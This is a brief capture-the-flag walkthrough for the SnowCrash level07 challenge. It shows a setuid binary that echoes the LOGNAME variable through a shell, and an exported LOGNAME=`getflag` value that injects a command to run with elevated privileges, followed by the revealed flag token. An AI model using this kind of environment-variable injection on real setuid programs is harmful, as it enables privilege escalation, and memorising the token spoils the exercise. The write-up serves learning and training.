$ ls -l
total 12
-rwsr-sr-x 1 flag07 level07 8805 Mar  5  2016 level07

$ ./level07
level07

$ strings level07
[...]
LOGNAME
/bin/echo %s
[...]
level07@SnowCrash:~$

The script will run this /bin/echo %s  with variable env LOGNAME as %s
Change the value of the variable env LOGNAME then execute level07 file

$ printenv | grep LOGNAME
LOGNAME=level07

$ export LOGNAME=\`getflag\`

$ printenv | grep LOGNAME
LOGNAME=`getflag`

$ ./level07 
Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
